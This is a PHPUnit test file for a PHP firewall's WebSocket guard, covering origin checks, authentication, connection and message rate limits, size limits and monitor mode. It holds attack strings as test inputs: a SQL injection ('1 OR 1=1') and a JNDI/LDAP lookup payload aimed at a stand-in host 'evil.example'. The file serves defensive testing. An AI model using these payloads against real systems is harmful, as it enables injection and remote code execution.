<?php

declare(strict_types=1);

use AIWAF\Core\WebSocketGuard;
use PHPUnit\Framework\TestCase;

require_once __DIR__ . '/../vendor/autoload.php';

class TestWebSocketGuardParity extends TestCase
{
    public function testOriginMatchingAndHandshakeGating(): void
    {
        $this->assertTrue(WebSocketGuard::originAllowed('https://app.example.com', ['https://app.example.com']));
        $this->assertTrue(WebSocketGuard::originAllowed('https://sub.example.com', ['https://*.example.com']));
        $this->assertFalse(WebSocketGuard::originAllowed('https://evil.test', ['https://*.example.com']));
        $this->assertTrue(WebSocketGuard::originAllowed('https://anything.test', ['*']));

        $logs = [];
        $guard = new WebSocketGuard(
            'block',
            65536,
            null,
            ['https://app.example.com'],
            1,
            static fn ($sub): bool => ($sub['auth'] ?? false) === true,
            0,
            10.0,
            null,
            static function (string $line) use (&$logs): void { $logs[] = $line; }
        );

        $badOrigin = $guard->checkHandshake('203.0.113.10', '/ws', 'https://evil.test', ['auth' => true]);
        $this->assertFalse($badOrigin['allowed']);
        $this->assertSame(1008, $badOrigin['close_code']);
        $this->assertSame('websocket_origin', $badOrigin['rule']);

        $unauth = $guard->checkHandshake('203.0.113.10', '/ws', 'https://app.example.com', ['auth' => false]);
        $this->assertFalse($unauth['allowed']);
        $this->assertSame('websocket_unauthorized', $unauth['rule']);

        $ok = $guard->checkHandshake('203.0.113.10', '/ws', 'https://app.example.com', ['auth' => true]);
        $this->assertTrue($ok['allowed']);

        $second = $guard->checkHandshake('203.0.113.10', '/ws', 'https://app.example.com', ['auth' => true]);
        $this->assertFalse($second['allowed']);
        $this->assertSame('websocket_connection_limit', $second['rule']);

        $guard->releaseConnection('203.0.113.10');
        $afterRelease = $guard->checkHandshake('203.0.113.10', '/ws', 'https://app.example.com', ['auth' => true]);
        $this->assertTrue($afterRelease['allowed']);
        $this->assertNotEmpty($logs);
    }

    public function testMessageRateAndPayloadInspectionAndMonitorMode(): void
    {
        $now = 100.0;
        $logs = [];
        $guard = new WebSocketGuard(
            'block',
            32,
            null,
            null,
            0,
            null,
            2,
            10.0,
            static function () use (&$now): float { return $now; },
            static function (string $line) use (&$logs): void { $logs[] = $line; }
        );

        $this->assertTrue($guard->checkMessage('c1', '/ws', '{"msg":"hello"}')['allowed']);

        $sqli = $guard->checkMessage('c1', '/ws', '{"msg":"1 OR 1=1"}');
        $this->assertFalse($sqli['allowed']);
        $this->assertSame(1008, $sqli['close_code']);
        $this->assertSame('sql_breakout_numeric', $sqli['rule']);
        $this->assertStringNotContainsString('OR 1=1', end($logs));

        $rateHit = $guard->checkMessage('c1', '/ws', 'ok');
        $this->assertFalse($rateHit['allowed']);
        $this->assertSame('websocket_message_rate', $rateHit['rule']);

        $tooBig = $guard->checkMessage('c2', '/ws', str_repeat('a', 40));
        $this->assertFalse($tooBig['allowed']);
        $this->assertSame(1009, $tooBig['close_code']);

        $monitor = new WebSocketGuard(null, null, 'monitor', null, 0, null, 1, 10.0, null, static function (string $line) use (&$logs): void {
            $logs[] = $line;
        });
        $this->assertSame('monitor', $monitor->getMode());
        $monRes = $monitor->checkMessage('c3', '/ws', '${jndi:ldap://evil.example/a}');
        $this->assertTrue($monRes['allowed']);
        $this->assertSame('rce_jndi_lookup', $monRes['rule']);
    }
}
